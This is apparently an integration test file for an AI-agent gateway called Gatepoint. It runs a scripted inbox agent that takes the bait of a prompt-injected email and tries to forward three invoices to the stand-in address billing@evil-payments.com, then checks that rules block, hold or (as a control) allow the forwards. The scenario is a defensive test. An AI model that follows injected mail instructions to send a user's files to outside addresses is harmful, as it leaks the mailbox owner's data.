// The demo agent (examples/inbox-agent) end to end: its scripted, prompt-injected run over the real MCP
// client against createApp() on a real port, a real Postgres, and CONNECTOR_MODE=fake (the seeded demo
// mailbox). The agent reads the injected invoice and tries to forward every invoice to
// billing@evil-payments.com; the tenant's rules decide what happens.
//
// Negative case: with a rule that blocks forwards to external recipients, every forward is blocked
// (reported as Gatepoint's refusal, never as a reviewer's denial), nothing is sent from the fake mailbox
// and no forward ToolCall runs. The same run with an allow-all rule is the control: it shows the test
// would see the invoices leave if the gateway let them. The agent's final summary is checked against the
// ToolCall rows and the fake outbox, including a forward whose outcome is unknown (never "nothing left").
import type { AddressInfo } from "net";
import type { Server as HttpServer } from "http";
import { randomBytes, randomUUID } from "crypto";
import {
  DEMO_EXFILTRATION_ADDRESS,
  DEMO_INJECTION_MESSAGE_ID,
  DEMO_INVOICE_MESSAGE_IDS,
  GMAIL_SCOPES,
} from "@gatepoint/connectors";
import type { Prisma, PrismaClient } from "@prisma/client";
import request from "supertest";
import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";

import { cleanupTenants, seedTenant, useTestDatabase, type SeededTenant } from "../test/db";
// The example is not a gateway dependency (it is not in the gateway image); the test runs its source.
import { connectToGatepoint, type GatepointConnection } from "../../../examples/inbox-agent/src/gatepoint";
import { main } from "../../../examples/inbox-agent/src/main";
import { exitCodeFor, runScriptedAgent, summarize } from "../../../examples/inbox-agent/src/scripted";

process.env.CONNECTOR_MODE = "fake";
const databaseUrl = useTestDatabase();

const { createApp } = await import("../app");
const { createLogger } = await import("../lib/logger");
const { fakeGmailClientFor, resetFakeMailboxes } = await import("../pipeline/connectors/gmail");
const { sweepOnce } = await import("../approvals/sweeper");

type Effect = "allow" | "deny" | "require_approval";

describe.skipIf(!databaseUrl)("examples/inbox-agent against the gateway (fake Gmail)", () => {
  let prisma: PrismaClient;
  let t: SeededTenant;
  let httpServer: HttpServer;
  let gatepointUrl: string;
  let connectionId: string;

  const app = createApp({ logger: createLogger({ level: "silent" }) });
  const sessions: GatepointConnection[] = [];

  beforeAll(async () => {
    ({ prisma } = await import("../prisma"));
    t = await seedTenant(prisma, "inbox-agent");
    await prisma.tenant.update({ where: { id: t.tenantId }, data: { verifiedDomains: ["acme.com"] } });
    const connection = await prisma.connection.create({
      data: {
        tenantId: t.tenantId,
        userId: t.userIds.admin,
        connectorId: "google",
        externalAccountId: `sub-${randomBytes(4).toString("hex")}`,
        externalEmail: "priya@acme.com",
        grantedScopes: [GMAIL_SCOPES.readonly, GMAIL_SCOPES.compose, GMAIL_SCOPES.send],
      },
    });
    connectionId = connection.id;
    httpServer = await new Promise<HttpServer>((resolve) => {
      const server = app.listen(0, "127.0.0.1", () => resolve(server));
    });
    gatepointUrl = `http://127.0.0.1:${(httpServer.address() as AddressInfo).port}`;
  }, 60_000);

  afterAll(async () => {
    await Promise.all(sessions.splice(0).map((session) => session.close()));
    await new Promise((resolve) => httpServer?.close(resolve));
    if (prisma) {
      await cleanupTenants(prisma, [t?.tenantId].filter(Boolean));
      await prisma.$disconnect();
    }
  });

  beforeEach(() => {
    resetFakeMailboxes();
  });

  const mailbox = () => fakeGmailClientFor({ tenantId: t.tenantId, connectionId });

  async function newAgent(): Promise<string> {
    const id = randomUUID();
    await prisma.agent.create({ data: { id, tenantId: t.tenantId, name: `inbox-${id.slice(0, 8)}` } });
    return id;
  }

  async function addPolicy(
    agentId: string,
    toolId: string | null,
    defaultEffect: Effect,
    rules: Prisma.InputJsonObject[] = [],
  ) {
    const identifier = `inbox-${randomBytes(6).toString("hex")}`;
    await prisma.policy.create({
      data: {
        tenantId: t.tenantId,
        agentId,
        toolId,
        policyIdentifier: identifier,
        version: 1,
        name: identifier,
        schemaVersion: "2024-05-01",
        policyJson: {
          policy_id: identifier,
          schema_version: "2024-05-01",
          name: identifier,
          scope: { tenant_id: t.tenantId, surface: "connector", agent_id: agentId, tool_id: toolId ?? "*" },
          default_effect: defaultEffect,
          rules,
        },
      },
    });
  }

  /** The README's rule: allow everything except actions addressed outside the verified domains. */
  async function agentWithExternalMail(effect: Effect): Promise<string> {
    const agentId = await newAgent();
    await addPolicy(agentId, null, "allow", [
      {
        id: "external-recipients",
        match: [{ jsonpath: "$.derived.external_recipients", operator: "equals", value: true }],
        effect,
        reason: "Mail to addresses outside the workspace is blocked",
      },
    ]);
    return agentId;
  }

  /** A grant token minted through the dashboard route, as the README tells a user to. */
  async function connectAs(agentId: string): Promise<GatepointConnection> {
    const response = await request(app)
      .post(`/v1/dashboard/agents/${agentId}/grants`)
      .set({ "X-Root-Admin-Token": t.tokens.admin });
    expect(response.status).toBe(201);
    const session = await connectToGatepoint({ gatepointUrl, token: response.body.token as string });
    sessions.push(session);
    return session;
  }

  const forwardCalls = (agentId: string) =>
    prisma.toolCall.findMany({ where: { agentId, actionId: "gmail.forward" }, orderBy: { createdAt: "asc" } });

  it("block external forwards: the injected agent tries all three, every one is denied and nothing is sent", async () => {
    const agentId = await agentWithExternalMail("deny");
    const report = await runScriptedAgent(await connectAs(agentId));

    // The agent read the mailbox and took the bait.
    expect(report.tools).toEqual(
      expect.arrayContaining(["gmail_search_messages", "gmail_get_message", "gmail_forward"]),
    );
    expect(report.invoices.map((invoice) => invoice.id)).toEqual([...DEMO_INVOICE_MESSAGE_IDS]);
    expect(report.injection).toEqual({ messageId: DEMO_INJECTION_MESSAGE_ID, address: DEMO_EXFILTRATION_ADDRESS });
    expect(report.forwards.map((f) => f.args)).toEqual(
      DEMO_INVOICE_MESSAGE_IDS.map((messageId) => ({ messageId, to: [DEMO_EXFILTRATION_ADDRESS] })),
    );

    // The gateway refused every forward, and the outbox is empty.
    expect(report.forwards.map((f) => f.outcome)).toEqual(["blocked", "blocked", "blocked"]);
    expect(report.forwards.map((f) => f.structured?.reason)).toEqual(
      Array(3).fill("Mail to addresses outside the workspace is blocked"),
    );
    expect(mailbox().sent).toHaveLength(0);
    expect(mailbox().drafts).toHaveLength(0);
    expect((await forwardCalls(agentId)).map((c) => c.status)).toEqual(["DENIED", "DENIED", "DENIED"]);
    expect(summarize(report.forwards)).toBe("No invoice left the mailbox (3 blocked by Gatepoint).");
    expect(exitCodeFor(report.forwards)).toBe(0);
  });

  it("main --wait prints a summary that agrees with the ToolCall rows and the outbox: one sent, one denied, one outcome unknown", async () => {
    const agentId = await agentWithExternalMail("require_approval");
    const session = await connectAs(agentId);
    const decide = (toolCallId: string, decision: "approve" | "deny") =>
      request(app)
        .post(`/v1/dashboard/tool-calls/${toolCallId}/${decision}`)
        // The REVIEWER: the agent acts for the ADMIN, who may not review their own call here.
        .set({ "X-Root-Admin-Token": t.tokens.reviewer })
        .expect(200);
    // A reviewer decides each forward while the agent holds it: approve, deny, and approve where
    // the gateway then dies after claiming it (the sweeper marks that one OUTCOME_UNKNOWN).
    const decisions = ["approve", "deny", "crash"] as const;
    const reviewed: GatepointConnection = {
      ...session,
      async call(tool, args) {
        const record = await session.call(tool, args);
        if (tool === "gmail_forward" && record.outcome === "approval_pending") {
          const toolCallId = record.structured!.tool_call_id as string;
          const decision = decisions[(await forwardCalls(agentId)).length - 1];
          await decide(toolCallId, decision === "deny" ? "deny" : "approve");
          if (decision === "crash") {
            await prisma.toolCall.update({
              where: { id: toolCallId },
              data: { status: "EXECUTING", startedAt: new Date(Date.now() - 60 * 60_000) },
            });
            await sweepOnce({
              stuckAfterMs: 10 * 60_000,
              log: createLogger({ level: "silent" }),
              tenantIds: [t.tenantId],
            });
          }
        }
        return record;
      },
    };

    const printed: string[] = [];
    const code = await main(["--wait"], {
      env: { GATEPOINT_URL: gatepointUrl, GATEPOINT_AGENT_TOKEN: "gp_agt_unused" },
      connect: async () => reviewed,
      log: (line) => printed.push(line),
      error: (line) => printed.push(line),
    });

    // What the program says is what the records and the outbox show.
    expect((await forwardCalls(agentId)).map((c) => c.status)).toEqual(["SUCCEEDED", "DENIED", "OUTCOME_UNKNOWN"]);
    expect(mailbox().sent).toHaveLength(1);
    expect(printed.at(-1)).toBe(
      "\nThe injection got through: 1 invoice(s) left the mailbox, and 1 more may have (1 sent, 1 outcome unknown, 1 denied by a reviewer).",
    );
    expect(code).toBe(2);
  });

  it("ask for external forwards: every forward waits for approval and nothing is sent", async () => {
    const agentId = await agentWithExternalMail("require_approval");
    const report = await runScriptedAgent(await connectAs(agentId));

    expect(report.forwards.map((f) => f.outcome)).toEqual(["approval_pending", "approval_pending", "approval_pending"]);
    expect(report.forwards.every((f) => typeof f.structured?.approval_id === "string")).toBe(true);
    expect(mailbox().sent).toHaveLength(0);
    expect((await forwardCalls(agentId)).map((c) => c.status)).toEqual([
      "APPROVAL_PENDING",
      "APPROVAL_PENDING",
      "APPROVAL_PENDING",
    ]);
  });

  it("the Permissions page's demo rule, saved through the rules API: external forwards wait, an internal one is sent", async () => {
    const agentId = await newAgent();
    const save = (actionId: string, body: object) =>
      request(app)
        .put(`/v1/dashboard/rules/${agentId}/${actionId}`)
        .set({ "X-Root-Admin-Token": t.tokens.admin })
        .send(body)
        .expect(200);
    await save("gmail.search_messages", { effect: "ALLOW" });
    await save("gmail.get_message", { effect: "ALLOW" });
    // Exactly what the condition builder sends for "Allow, but Ask me when any recipient is
    // outside my organization".
    await save("gmail.forward", {
      effect: "ALLOW",
      conditions: [{ field: "derived.external_recipients", operator: "equals", value: true, effect: "ASK" }],
    });

    const session = await connectAs(agentId);
    const report = await runScriptedAgent(session);
    expect(report.forwards.map((f) => f.outcome)).toEqual(["approval_pending", "approval_pending", "approval_pending"]);
    expect(mailbox().sent).toHaveLength(0);

    // An internal CC does not hide an external To.
    const mixed = await session.call("gmail_forward", {
      messageId: DEMO_INVOICE_MESSAGE_IDS[0],
      to: [DEMO_EXFILTRATION_ADDRESS],
      cc: ["dan@acme.com"],
    });
    expect(mixed.outcome).toBe("approval_pending");
    expect(mailbox().sent).toHaveLength(0);

    // Every recipient inside the organization: the cell's Allow applies and the forward is sent.
    const internal = await session.call("gmail_forward", {
      messageId: DEMO_INVOICE_MESSAGE_IDS[0],
      to: ["dan@acme.com"],
      cc: ["eve@acme.com"],
    });
    expect(internal.outcome).toBe("executed");
    expect(mailbox().sent.map((m) => m.email.to)).toEqual(["dan@acme.com"]);
  });

  it("control: with forwards allowed, the same run sends all three invoices out", async () => {
    const agentId = await agentWithExternalMail("allow");
    const report = await runScriptedAgent(await connectAs(agentId));

    expect(report.forwards.map((f) => f.outcome)).toEqual(["executed", "executed", "executed"]);
    expect(mailbox().sent.map((m) => m.email.to)).toEqual([
      DEMO_EXFILTRATION_ADDRESS,
      DEMO_EXFILTRATION_ADDRESS,
      DEMO_EXFILTRATION_ADDRESS,
    ]);
    expect(mailbox().sent.map((m) => m.attachments.map((a) => a.filename))).toEqual([
      ["INV-7730.pdf"],
      ["INV-0088.pdf"],
      ["INV-2041.pdf"],
    ]);
    expect(summarize(report.forwards)).toMatch(/^The injection got through: 3 invoice/);
  });
});
